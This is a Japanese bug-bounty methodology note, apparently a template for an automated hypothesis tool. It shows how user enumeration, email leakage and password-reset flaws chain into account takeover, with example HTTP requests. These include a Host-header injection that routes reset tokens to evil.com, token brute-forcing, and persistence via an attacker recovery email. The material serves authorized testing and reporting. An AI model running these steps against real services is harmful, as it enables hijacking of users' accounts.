# 攻撃チェーン: 情報漏洩 → アカウント乗っ取り (ATO)

個々の脆弱性は P3-P2 だが、チェーンとして組み合わせることで P1 (Account Takeover) に昇格する。
Bug Bounty で最も報告価値の高いチェーンパターンの一つ。

---

## チェーン概要

```
Step 1: ユーザー列挙
    │  (IDOR / エラーメッセージ差異 / レスポンスタイミング差異)
    ▼
Step 2: メールアドレス取得
    │  (情報漏洩 / APIレスポンスの過剰な情報)
    ▼
Step 3: パスワードリセットの欠陥
    │  (トークン推測 / Host header injection / レートリミット不在)
    ▼
Step 4: アカウント乗っ取り
       (パスワード変更 / セッション窃取 / 永続的アクセス)
```

**単体の評価**: 各ステップは個別には P3 (low-medium severity)
**チェーンの評価**: 全ステップの組み合わせで P1 (critical - Account Takeover)

---

## Step 1: ユーザー列挙

### パターン 1A: IDORによるユーザー列挙

```http
# 数値IDの場合 - 連番でユーザーの存在を確認
GET /api/users/1 HTTP/1.1
Host: api.target.com
Authorization: Bearer <valid_token>

# 200 → ユーザー存在
# 404 → ユーザー不在
# ID 1-10000 を走査してユーザー一覧を構築
```

### パターン 1B: エラーメッセージ差異

```http
# 登録フォームでメールアドレスの存在確認
POST /api/register HTTP/1.1
Host: target.com
Content-Type: application/json

{"email": "victim@example.com", "password": "test123"}

# 存在する場合: {"error": "Email already registered"}
# 存在しない場合: {"error": "Invalid email format"} or 成功
```

### パターン 1C: レスポンスタイミング差異

```http
# ログインフォームで存在確認
POST /api/login HTTP/1.1
Host: target.com
Content-Type: application/json

{"email": "victim@example.com", "password": "wrong"}

# 存在するユーザー: 300ms (パスワードハッシュ比較が実行される)
# 存在しないユーザー: 50ms (即座にエラー返却)
```

### パターン 1D: パスワードリセットでの存在確認

```http
POST /api/password-reset HTTP/1.1
Host: target.com
Content-Type: application/json

{"email": "victim@example.com"}

# 存在する場合: {"message": "Reset link sent"}
# 存在しない場合: {"error": "No account found with this email"}
```

---

## Step 2: メールアドレス取得

### パターン 2A: APIレスポンスの過剰な情報

```http
# ユーザープロファイル API がメールアドレスを返す
GET /api/users/1337 HTTP/1.1
Host: api.target.com
Authorization: Bearer <any_valid_token>

# レスポンス:
{
  "id": 1337,
  "username": "johndoe",
  "email": "john.doe@company.com",    ← 本来は非公開
  "phone": "+1-555-0123",              ← 本来は非公開
  "role": "user",
  "created_at": "2024-01-15T10:00:00Z"
}
```

### パターン 2B: GraphQL での過剰なフィールド取得

```graphql
# イントロスペクションで利用可能なフィールドを発見
query {
  user(id: 1337) {
    id
    username
    email          # アクセス制御なしでメールが取得可能
    phone
    recoveryEmail  # リカバリーメールも取得可能な場合
  }
}
```

### パターン 2C: 検索機能による漏洩

```http
# ユーザー検索APIが詳細情報を返す
GET /api/users/search?q=john HTTP/1.1
Host: api.target.com
Authorization: Bearer <any_valid_token>

# レスポンスにメールアドレスが含まれる
```

### パターン 2D: エクスポート機能による漏洩

```http
# CSVエクスポート等がメールアドレスを含む
GET /api/reports/users?format=csv HTTP/1.1
Host: api.target.com
Authorization: Bearer <admin_or_user_token>
```

---

## Step 3: パスワードリセットの欠陥

### パターン 3A: トークン推測可能性

```http
# パスワードリセット要求
POST /api/password-reset HTTP/1.1
Host: target.com
Content-Type: application/json

{"email": "victim@example.com"}

# リセットリンク: https://target.com/reset?token=123456
# トークンが6桁数字 → ブルートフォース可能 (100万通り)
# トークンがタイムスタンプベース → 時刻を推測して生成可能
# トークンがUUID v1 → タイムスタンプ+MACアドレスから推測可能
```

### パターン 3B: Host Header Injection

```http
# 攻撃者が制御するホストをHost headerに設定
POST /api/password-reset HTTP/1.1
Host: evil.com
Content-Type: application/json

{"email": "victim@example.com"}

# 被害者に送信されるメール:
# "Click here to reset: https://evil.com/reset?token=abc123"
# 被害者がクリック → 攻撃者のサーバーにトークンが送信される
```

```http
# X-Forwarded-Host を使うバリエーション
POST /api/password-reset HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com
Content-Type: application/json

{"email": "victim@example.com"}
```

### パターン 3C: レートリミット不在

```http
# 短いトークンをブルートフォース
# 4桁数字トークンの場合、10000回のリクエストで突破
POST /api/password-reset/verify HTTP/1.1
Host: target.com
Content-Type: application/json

{"email": "victim@example.com", "token": "0000"}
{"email": "victim@example.com", "token": "0001"}
...
{"email": "victim@example.com", "token": "9999"}
```

### パターン 3D: トークン再利用

```http
# 使用済みトークンが無効化されていない
# 1. リセット要求 → トークンAを取得
# 2. トークンAでパスワード変更
# 3. 再度トークンAでパスワード変更 → 成功 (脆弱)
```

---

## Step 4: アカウント乗っ取り

### パターン 4A: パスワード変更

```http
# リセットトークンでパスワードを変更
POST /api/password-reset/confirm HTTP/1.1
Host: target.com
Content-Type: application/json

{
  "token": "<stolen_or_bruteforced_token>",
  "new_password": "attacker_password_123"
}

# 成功 → 被害者のパスワードが変更される
# 攻撃者は新しいパスワードでログイン可能
```

### パターン 4B: セッション窃取 (リセット時にセッションが返される場合)

```http
# パスワードリセット成功時にセッションが自動発行される
POST /api/password-reset/confirm HTTP/1.1
Host: target.com
Content-Type: application/json

{"token": "<stolen_token>", "new_password": "new123"}

# レスポンス:
{
  "message": "Password updated",
  "session_token": "eyJ...",     ← 即座にログイン状態
  "refresh_token": "ref_..."     ← 永続的アクセス
}
```

### パターン 4C: 永続的アクセスの確立

```http
# 乗っ取り後、以下の操作で永続化:
# 1. リカバリーメールの変更
PUT /api/users/me/settings HTTP/1.1
{"recovery_email": "attacker@evil.com"}

# 2. 2FAの設定 (攻撃者のデバイス)
POST /api/users/me/2fa/enable HTTP/1.1
{"method": "totp"}

# 3. APIキーの生成
POST /api/users/me/api-keys HTTP/1.1
{"name": "backup"}
```

---

## 実際の報告例パターン

### 報告テンプレート

```
Title: Account Takeover via Information Leak + Password Reset Vulnerability Chain

Severity: Critical (P1)

Summary:
A chain of vulnerabilities allows an attacker to take over any user account:
1. User enumeration via IDOR in /api/users/{id} (Low)
2. Email address leak in user profile API response (Medium)
3. Password reset token brute-force due to weak token generation (Medium)

Combined Impact: Full account takeover of any user

Steps to Reproduce:
1. [Step 1 details with requests]
2. [Step 2 details with requests]
3. [Step 3 details with requests]
4. [Step 4 - demonstrate account access]

Impact:
- Attacker can take over any user account
- Access to all user data including [PII types]
- Ability to perform actions as the victim
- Affects all N users of the platform
```

### インパクトの強調ポイント

- 影響を受けるユーザー数 (全ユーザーか特定グループか)
- アクセス可能なデータの種類 (PII、金融情報、企業秘密)
- 攻撃の自動化可能性 (スクリプトで大量実行可能か)
- 被害者の操作不要 (フィッシングなしで完結するか)

---

## 仮説エンジンでの活用

### チェーン候補の検出条件

以下の仮説が同一ターゲット内に存在する場合、このチェーンテンプレートを適用:

1. **ユーザー列挙** (カテゴリ a: IDOR) + **情報漏洩** (カテゴリ a: IDOR のレスポンスにメール含む)
2. **パスワードリセットの欠陥** (カテゴリ c: 認証フロー) のいずれか:
   - トークンの推測可能性
   - Host header injection
   - レートリミット不在
   - トークン再利用

### confidence の計算

```
chain_confidence = step1_confidence × step2_confidence × step3_confidence
```

各ステップの confidence が 0.5 でも、チェーン全体では 0.125 となる。
しかし、チェーンのインパクトが critical (P1) であるため、
低い chain_confidence でもテストする価値がある。
